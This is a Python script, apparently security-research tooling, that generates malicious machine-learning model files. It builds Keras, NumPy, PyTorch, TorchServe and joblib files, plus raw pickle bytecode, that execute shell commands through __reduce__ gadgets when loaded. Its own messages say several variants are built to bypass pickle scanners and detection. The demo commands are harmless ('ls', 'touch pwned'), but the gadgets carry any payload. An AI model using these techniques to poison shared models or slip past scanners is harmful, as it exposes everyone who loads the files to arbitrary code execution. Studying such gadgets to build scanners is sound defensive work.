import os
import random

log_red = lambda x: print(f"\033[31m{x}\33[0m")
log_yellow = lambda x: print(f"\033[33m{x}\33[0m")
log_blue = lambda x: print(f"\033[34m{x}\33[0m")

class MaliciousModelGen:
    def __init__(self):
        pass
    
    @staticmethod
    def choose_undetectable_pickle():
        pickle_exp_path = '../gadget/exploits/malicious_pkls'
        files = list(os.listdir(pickle_exp_path))
        file_paths = [os.path.join(pickle_exp_path, x) for x in files]
        #return random.choice(file_paths)
        return file_paths[0]

    def keras_gen(self, format, load=True):
        import tensorflow as tf
        from tensorflow import keras
        from keras.src.saving import saving_lib

        def create_model():
            model = tf.keras.Sequential([
                keras.layers.Dense(512, activation='relu', input_shape=(784,)),
                keras.layers.Dropout(0.2),
                keras.layers.Dense(10)
            ])

            model.compile(optimizer='adam',
                            loss=tf.keras.losses.SparseCategoricalCrossentropy(from_logits=True),
                            metrics=[tf.keras.metrics.SparseCategoricalAccuracy()])

            return model
        log_yellow('[+] First, let us create a standard keras model named `test_model.keras`!')
        model = create_model()
        saving_lib.save_model(model, 'test_model.keras', weights_format='npz')
        log_yellow('[+] test_model.keras created!')

        if format == 'pickle':
            pkl = self.choose_undetectable_pickle()
            os.system('unzip -d test_model test_model.keras')
            os.system(f'cp -f {pkl} test_model/model.weights.npz')
            os.system('cd test_model; zip ../test_model.keras *')
            os.system('rm -rf test_model')
            log_yellow('[+] We have replaced the npz with a malicious pickle file!')
            log_yellow('[+] Load it to trigger RCE!')
            if load:
                tf.keras.models.load_model('test_model.keras')
        
        elif format == 'npz':
            import numpy as np

            class Exploit:
                    def __reduce__(self):
                            return (__import__('os').system, ("touch pwned",))

            np.savez_compressed('model.weights.npz', __root__=Exploit())

            # config file
            import json
            my_json={
            "class_name": "Adam",
            "config": {
                "amsgrad": False,
                "beta_1": 0.8999999761581421,
                "beta_2": 0.9990000128746033,
                "decay": 0.0,
                "epsilon": 1e-07,
                "learning_rate": 0.0010000000474974513,
                "name": "Adam"
            },
            "module": "keras.optimizers",
            "load_own_variables":"xxx"
            }
            with open('config.json','w') as f:
                f.write(json.dumps(my_json))

            os.system('zip -o test_model.keras model.weights.npz config.json')
            os.system('rm -rf config.json')
            os.system('rm -rf model.weights.npz')
            log_yellow('[+] Load it to trigger RCE!')
            if load:
                tf.keras.models.load_model('test_model.keras')
                log_yellow('[+] `pwned` file should be created.')


        elif format == 'strongzip':
            pkl = self.choose_undetectable_pickle()
            os.system('mkdir test_model')
            os.system('unzip -d ./test_model/test_model test_model.keras')
            os.system(f'cp -f {pkl} test_model/test_model/model.weights.npz')
            os.system(f'cd test_model; cp test_model/* .')
            os.system('cd test_model; zip -r ../test_model.keras *')
            os.system('rm -rf test_model')
            log_yellow('[+] We have replaced the npz with a malicious pickle file \
                       and also make a strong file structure to bypass the detection!')
            log_yellow('[+] Load it to trigger RCE!')
            if load:
                tf.keras.models.load_model('test_model.keras')

        else:
            log_red('[-] The given format is not supported!')
            exit(0)

    def numpy_gen(self, format, load=True):
        import numpy as np
        if format == 'pickle':
            pkl = self.choose_undetectable_pickle()
            os.system(f'cp {pkl} ./test_model.npy')
            if load:
                np.load('test_model.npy', allow_pickle=True)

        elif format == 'zip':
            log_yellow('[+] You may need to craft the PoC by youeself by selecting your lovely gadget from gadgets!')
            log_yellow('[+] Here I will provide an example:')
            from numpy.f2py.capi_maps import getinit

            class Exploit:
                def __reduce__(self):
                    return (getinit, ('dummy', {'=': '__import__("os").system("ls")', 'typespec': 'complex'}))
            np.savez('./test_model.npz', Exploit())
            if load:
                x = np.load('./test_model.npz', allow_pickle=True)
                x['arr_0']

        else:
            log_red('[-] The given format is not supported!')
            exit(0)

    def pytorch_gen(self, format, force_use_gadget=False, load=True):
        import torch
        if format == 'pickle':
            pkl = self.choose_undetectable_pickle()
            os.system(f'cp {pkl} ./test_model.pt')
            if load:
                torch.load('test_model.pt')

        elif format == 'zip':
            x = b""
            torch.save(x, 'test_model.pt')
            log_yellow('[+] Now, the .pt file is saved, let us patch it!')

            pkl = self.choose_undetectable_pickle()
            os.system('unzip test_model.pt')
            os.system(f'cp -f {pkl} ./test_model/data.pkl')
            os.system('zip -r test_model.pt test_model')
            os.system('rm -rf test_model')
            log_yellow('[+] Patched! Try to load it and get ACE!')
            if load:
                torch.load('test_model.pt')

        elif format == 'tar':
            class MyModule(torch.nn.Module):
                def __reduce__(self):
                    return (os.system, ('ls',))

            torch.save(MyModule(), './test_model.pt')
            log_yellow('[+] Now, the .pt file is saved, let us patch it!')
            os.system('unzip test_model.pt')
            if force_use_gadget:
                pkl = self.choose_undetectable_pickle()
                os.system(f'cp -f {pkl} test_model/data.pkl')
            os.system('cp test_model/data.pkl test_model/storages')
            os.system('cp test_model/data.pkl test_model/tensors')
            os.system('cp test_model/data.pkl test_model/pickle')
            os.system('tar -cf test_model.pt -C test_model storages pickle tensors version')
            os.system('rm -rf test_model')
            log_yellow('[+] Patched! Try to load it and get ACE!')
            if load:
                torch.load('test_model.pt')
        else:
            log_red('[-] The given format is not supported!')
            exit(0)

    def torchserve_gen(self, torch_format, archive_format, torch_model_file_path = None, load=True):
        if archive_format not in ['tgz', 'zip-store']:
            log_red('[-] The given format is not supported!')
        if torch_model_file_path is None:
            log_yellow('[+] First, generate torch model using format: %s' % torch_format)
            self.pytorch_gen(torch_format, load=False)
            log_yellow('[+] Torch model generated! Then, generate .mar model!')
            torch_model_file_path = './test_model.pt'
        else:
            log_yellow('[+] Using your own pytorch model! Then, generate .mar model!')
        cmd = f"""torch-model-archiver --model-name marmodel \
            --version 1.0 \
            --serialized-file {torch_model_file_path} \
            --model-file model.py \
            --archive-format {archive_format} \
            --export-path model_store \
            --handler image_classifier \
            --force"""
        os.system(cmd)
        # os.system('mv ./model_store/marmodel.tar.gz ./model_store/marmodel.mar')
        log_yellow('[+] .mar model generated! Try to load it to achieve ACE!')
        if load:
            if archive_format == 'tgz':
                serve_cmd = 'torchserve --start --ncs --model-store model_store --models marmodel.tar.gz'
            else:
                serve_cmd = 'torchserve --start --ncs --model-store model_store --models marmodel.mar'
            os.system(serve_cmd)

    def joblib_gen(self, format):
        import joblib
        if format == 'compress':
            """
            register_compressor("zlib", ZlibCompressorWrapper())
            register_compressor("gzip", GzipCompressorWrapper())
            register_compressor("bz2", BZ2CompressorWrapper())
            register_compressor("lzma", LZMACompressorWrapper())
            register_compressor("xz", XZCompressorWrapper())
            register_compressor("lz4", LZ4CompressorWrapper())
            """
            class MyModule():
                def __reduce__(self):
                    return (os.system, ('ls',))
            #compressor = random.choice(['zlib', 'gzip', 'bz2', 'lzma', 'xz', 'lz4'])
            compressor = "gzip"
            level = random.randint(1, 9)
            log_yellow(f'[+] Saving joblib file with compression {compressor}, level {level}')
            joblib.dump(MyModule(), 'test_model.joblib', compress=(compressor, level))
            joblib.load('./test_model.joblib')
        elif format == 'pickle':
            pkl = self.choose_undetectable_pickle()
            os.system(f'cp {pkl} test_model.joblib')
            joblib.load('./test_model.joblib')
        else:
            log_red('[-] The given format is not supported!')
            exit(0)

    def nemo_gen(self):
        pass

    def bad_pickle_bytecode_bypass(self):
        import pickle
        log_yellow('[+] Now, using bad pickle bytecode to bypass the pickle scanner!')
        payload = b"S'os'\nS'system'\n\x93S'ls'\n\x85R."
        with open('bad_pickle.pkl', 'wb') as f:
            f.write(payload)
        log_yellow('[+] Bad pickle file generated! Try to load it to achieve ACE!')
        pickle.load(open('bad_pickle.pkl', 'rb'))
        

    def bad_zip_bypass(self):
        pass

model_generator = MaliciousModelGen()
# model_generator.keras_gen(format='npz')
if __name__ == "__main__":
    model_generator.keras_gen(format='npz')